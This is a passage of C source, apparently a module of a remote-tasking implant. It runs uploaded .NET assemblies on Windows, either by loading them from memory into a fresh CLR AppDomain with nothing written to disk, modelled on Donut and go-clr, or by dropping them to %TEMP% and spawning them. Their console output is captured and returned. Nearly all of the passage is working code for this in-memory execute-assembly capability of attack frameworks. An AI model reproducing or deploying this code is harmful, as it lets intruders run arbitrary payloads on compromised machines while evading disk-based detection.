        bstrs = (BSTR *)xcalloc((size_t)(nparams ? nparams : 1),
                                sizeof(*bstrs));
        if (!wargv || !bstrs) {
            hr = E_OUTOFMEMORY;
            goto done;
        }
        for (int i = 0; i < nparams; i++) {
            const char *a = (shape == 2 || i < argc) ? argv[i] : "";
            wargv[i] = dotnet_to_wide(a);
            if (!wargv[i]) {
                hr = E_OUTOFMEMORY;
                goto done;
            }
            bstrs[i] = g_oa.SysAllocString(wargv[i]);
            if (!bstrs[i]) {
                hr = E_OUTOFMEMORY;
                goto done;
            }
        }
        *step_out = "MethodInfo.Invoke (params)";
        if (shape == 2) {
            sa_bstr = g_oa.SafeArrayCreateVector(VT_BSTR, 0, (ULONG)nparams);
            if (!sa_bstr) {
                hr = E_OUTOFMEMORY;
                goto done;
            }
            pv = NULL;
            hr = g_oa.SafeArrayAccessData(sa_bstr, &pv);
            if (FAILED(hr)) {
                goto done;
            }
            BSTR *slots = (BSTR *)pv; /* VT_BSTR array: BSTR pointers */
            for (int i = 0; i < nparams; i++) {
                slots[i] = bstrs[i];
            }
            g_oa.SafeArrayUnaccessData(sa_bstr);
            bstrs_in_sa = 1; /* sa_bstr owns them now (destroy frees them) */
        }
        sa_params = g_oa.SafeArrayCreateVector(VT_VARIANT, 0, 1);
        if (!sa_params) {
            hr = E_OUTOFMEMORY;
            goto done;
        }
        VARIANT v;
        memset(&v, 0, sizeof(v));
        if (shape == 2) {
            v.vt = VT_ARRAY | VT_BSTR;
            v.parray = sa_bstr;
        } else {
            v.vt = VT_BSTR;
            v.bstrVal = bstrs[0];
        }
        pv = NULL;
        hr = g_oa.SafeArrayAccessData(sa_params, &pv);
        if (FAILED(hr)) {
            goto done;
        }
        memcpy(pv, &v, sizeof(v)); /* the object[] element IS the parameter */
        g_oa.SafeArrayUnaccessData(sa_params);
    }
    /* shape == 0: sa_params stays NULL - Invoke_3 takes a NULL object[]
     * for a zero-parameter Main (Donut does exactly this). */

    /* -- run it. The instance argument is VT_NULL (the entry point is
     * static; Donut and go-clr pass the same). -- */
    *step_out = "MethodInfo.Invoke";
    VARIANT v_inst, v_result;
    memset(&v_inst, 0, sizeof(v_inst));
    v_inst.vt = VT_NULL;
    memset(&v_result, 0, sizeof(v_result));
    hr = method->lpVtbl->Invoke_3(method, v_inst, sa_params, &v_result);
    if (SUCCEEDED(hr)) {
        /* int Main -> VT_I4; void Main -> VT_EMPTY (-> 0). */
        *exit_out = (v_result.vt == VT_I4) ? (int)v_result.lVal : 0;
    }

done:
    /* Teardown. The outer object[] element is zeroed FIRST so its
     * destroy can never chase into what is freed explicitly below:
     * whether a VT_VARIANT array's destroy recursively frees nested
     * arrays/BSTRs varies by oleaut32 version (Donut's explicit
     * inner-first destroy hints Windows does not; Wine's does), and
     * zeroing makes the cleanup correct either way. */
    if (sa_params) {
        pv = NULL;
        if (SUCCEEDED(g_oa.SafeArrayAccessData(sa_params, &pv))) {
            memset(pv, 0, sizeof(VARIANT)); /* element 0 -> VT_EMPTY */
            g_oa.SafeArrayUnaccessData(sa_params);
        }
        g_oa.SafeArrayDestroy(sa_params);
    }
    if (sa_bstr && bstrs_in_sa) {
        g_oa.SafeArrayDestroy(sa_bstr); /* frees the BSTRs it holds */
    }
    if (bstrs && !bstrs_in_sa) {
        for (int i = 0; i < nparams; i++) {
            if (bstrs[i]) {
                g_oa.SysFreeString(bstrs[i]);
            }
        }
    }
    xfree(bstrs);
    if (wargv) {
        for (int i = 0; i < nparams; i++) {
            xfree(wargv[i]);
        }
        xfree(wargv);
    }
    if (sa_image) {
        g_oa.SafeArrayDestroy(sa_image);
    }
    if (sig_b) {
        g_oa.SysFreeString(sig_b);
    }
    xfree(sig_txt);
    if (mi_unk) {
        ((IUnknown *)mi_unk)->lpVtbl->Release(mi_unk);
    }
    if (asm_unk) {
        ((IUnknown *)asm_unk)->lpVtbl->Release(asm_unk);
    }
    /* Best-effort domain teardown: the next inline task starts clean and
     * the memory the target loaded is reclaimed. Failure is tolerated (a
     * stubborn foreground thread can make UnloadDomain block or fail -
     * documented v1 caveat). UnloadDomain runs BEFORE the releases: we
     * must hold a live reference for the call, then drop BOTH refs we
     * hold on the domain (CreateDomain's dom_unk and the QI'd ad_unk -
     * same object, two references, both need releasing). */
    if (dom_unk) {
        g_runtime_host->lpVtbl->UnloadDomain(g_runtime_host, dom_unk);
    }
    if (ad_unk) {
        ((IUnknown *)ad_unk)->lpVtbl->Release(ad_unk);
    }
    if (dom_unk) {
        ((IUnknown *)dom_unk)->lpVtbl->Release(dom_unk);
    }
    return hr;
}

static int dotnet_run_inline(const void *file, size_t file_len, int argc,
                             char **argv, strbuf *stdout_sb, strbuf *stderr_sb,
                             int *exit_out, char *err, size_t errlen)
{
    if (dotnet_runtime(err, errlen) != 0) {
        return -1;
    }
    if (dotnet_oa_init(err, errlen) != 0) {
        return -1;
    }
    if (dotnet_io_init(err, errlen) != 0) {
        return -1;
    }
    if (file_len > 0x7FFFFFFFu) { /* a SAFEARRAY bound is 32-bit */
        DN_FAIL("image too large for inline mode (%lu bytes) - use subproc",
                (unsigned long)file_len);
    }

    /* Reader threads first: they drain the process-lifetime capture
     * pipes while the target runs (and do a final drain after it
     * returns - see dotnet_io_init). The captures are HEAP-owned by
     * the threads (dn_reader_arg): a timed-out join used to leave the
     * reader writing the caller's dead stack buffers. */
    strbuf *out_cap = xmalloc(sizeof(*out_cap));
    strbuf *err_cap = xmalloc(sizeof(*err_cap));
    dn_reader_arg *out_arg = xmalloc(sizeof(*out_arg));
    dn_reader_arg *err_arg = xmalloc(sizeof(*err_arg));
    if (!out_cap || !err_cap || !out_arg || !err_arg) {
        xfree(out_cap);
        xfree(err_cap);
        xfree(out_arg);
        xfree(err_arg);
        DN_FAIL("out of memory");
    }
    sb_init(out_cap);
    sb_init(err_cap);
    *out_arg = (dn_reader_arg){g_pipe_out_read, out_cap, 0, 0, 0};
    *err_arg = (dn_reader_arg){g_pipe_err_read, err_cap, 0, 0, 0};
    api.ResetEvent(g_stop_event);
    /* The std-handle redirection is THIS task's contract: bind before
     * the Invoke, restore after the reader join. */
    dn_bind_std(1);
    HANDLE t_out =
        api.CreateThread(NULL, 0, dn_reader_thread, out_arg, 0, NULL);
    HANDLE t_err =
        api.CreateThread(NULL, 0, dn_reader_thread, err_arg, 0, NULL);
    if (!t_out || !t_err) {
        api.SetEvent(g_stop_event);
        int ow = dn_reader_join(t_out, out_arg, stdout_sb);
        int ew = dn_reader_join(t_err, err_arg, stderr_sb);
        dn_bind_std(0);
        if (ow) {
            sb_free(out_arg->sb);
            xfree(out_arg->sb);
            xfree(out_arg);
        }
        if (ew) {
            sb_free(err_arg->sb);
            xfree(err_arg->sb);
            xfree(err_arg);
        }
        DN_FAIL("CreateThread failed (error %lu)",
                (unsigned long)api.GetLastError());
    }

    char *sig_txt = NULL;
    const char *step = "?";
    HRESULT hr = dotnet_chain(file, file_len, argc, argv, exit_out, &step,
                              &sig_txt);

    /* Pulse the stop event and join the readers: everything the target
     * wrote is drained (the pipes themselves stay open - process
     * lifetime), and the standard handles go back to what they were
     * before the task. */
    api.SetEvent(g_stop_event);
    int out_owned = dn_reader_join(t_out, out_arg, stdout_sb);
    int err_owned = dn_reader_join(t_err, err_arg, stderr_sb);
    dn_bind_std(0);
    if (out_owned) {
        sb_free(out_arg->sb);
        xfree(out_arg->sb);
        xfree(out_arg);
    }
    if (err_owned) {
        sb_free(err_arg->sb);
        xfree(err_arg->sb);
        xfree(err_arg);
    }

    /* Redirected Console output uses the console OEM codepage (same as
     * every spawned-task stream). */
    oem_decode_strbuf(stdout_sb);
    oem_decode_strbuf(stderr_sb);

    if (FAILED(hr)) {
        if (sig_txt) {
            char msg[512];
            pic_snprintf(msg, sizeof(msg),
                         "unsupported inline Main signature \"%s\" - use "
                         "subproc",
                         sig_txt);
            xfree(sig_txt);
            DN_FAIL("%s", msg);
        }
        DN_FAIL("inline .NET %s failed (0x%08lX)", step, (unsigned long)hr);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* subproc: spawned process                                            */
/* ------------------------------------------------------------------ */

static int dotnet_run_subproc(const char *target, int argc, char **argv,
                              strbuf *stdout_sb, strbuf *stderr_sb,
                              int *exit_out, char *err, size_t errlen)
{
    strbuf cmdline;
    sb_init(&cmdline);
    sb_appendf(&cmdline, "\"%s\"", target);
    for (int i = 0; i < argc; i++) {
        append_quoted_arg(&cmdline, argv[i]);
    }

    run_status st;
    /* oem_decode: a .NET console app writing through a redirected pipe
     * uses the console OEM codepage, same as cmd.exe/powershell. */
    int rc = run_captured(cmdline.data, target, 1, stdout_sb, stderr_sb, &st);
    sb_free(&cmdline);
    if (rc != 0) {
        DN_FAIL("CreateProcess failed (error %lu)",
                (unsigned long)st.spawn_error);
    }
    *exit_out = st.timed_out ? -1 : st.exit_code;
    if (st.timed_out) {
        sb_free(stderr_sb);
        sb_append(stderr_sb, "task killed after timeout",
                  sizeof("task killed after timeout") - 1);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* entry point                                                         */
/* ------------------------------------------------------------------ */

int dotnet_run(int inline_mode, const void *file, size_t file_len, int argc,
               char **argv, strbuf *stdout_sb, strbuf *stderr_sb, int *exit_out,
               char *err, size_t errlen)
{
    *exit_out = -1;

    /* Inline hosting can only run managed Framework assemblies: sniff
     * the PE's COM descriptor directory (data directory 14) up front so
     * a wrong-mode file fails with guidance instead of a CLR error. */
    if (inline_mode && !dotnet_is_managed(file, file_len)) {
        DN_FAIL("not a .NET Framework assembly (no COM descriptor "
                "directory); inline mode needs a managed PE - use subproc "
                "for modern .NET or native executables");
    }

    if (inline_mode) {
        /* Fully in-memory, pure C: a fresh AppDomain per task Load_3s the
         * target image from bytes and Invoke_3s its entry point - no
         * helper assembly, nothing ever written to disk (see the chain
         * description at the top of this file). */
        return dotnet_run_inline(file, file_len, argc, argv, stdout_sb,
                                 stderr_sb, exit_out, err, errlen);
    }

    /* subproc: CreateProcess takes a PATH, so this is the one place the
     * feature writes the target to disk - materialize the upload under
     * %TEMP% and delete it after the run. The TK_DATA TLV length IS the
     * exact file size - there is no separate cap
     * (docs/protocol.md "Dotnet").
     *
     * GetTempFileNameA both picks a free name AND creates the file, and
     * its name scan leaves ERROR_ALREADY_EXISTS (183) sitting as the
     * thread's last error whenever it skips taken names. So: capture the
     * failing call's error BEFORE the cleanup DeleteFileA (otherwise a
     * stale 183 gets reported), and retry with a fresh name on failure
     * (a just-created file can be transiently held - AV, indexers, SMB
     * attribute caches). */
    char dir[MAX_PATH] = "";
    if (!api.GetTempPathA(sizeof(dir), dir)) {
        DN_FAIL("GetTempPathA failed (error %lu)",
                (unsigned long)api.GetLastError());
    }
    char target[MAX_PATH] = "";
    DWORD write_err = 0;
    int wrote = -1;
    for (int attempt = 0; attempt < 3; attempt++) {
        if (!api.GetTempFileNameA(dir, "gde", 0, target)) {
            DN_FAIL("GetTempFileNameA failed (error %lu)",
                    (unsigned long)api.GetLastError());
        }
        wrote = write_whole_file(target, file, file_len, 1);
        if (wrote == 0) {
            break;
        }
        write_err = api.GetLastError(); /* capture BEFORE DeleteFileA */
        api.DeleteFileA(target);
    }
    if (wrote != 0) {
        DN_FAIL("could not write the file to %%TEMP%% (error %lu)",
                (unsigned long)write_err);
    }

    int rc = dotnet_run_subproc(target, argc, argv, stdout_sb, stderr_sb,
                                exit_out, err, errlen);
    api.DeleteFileA(target);
    return rc;
}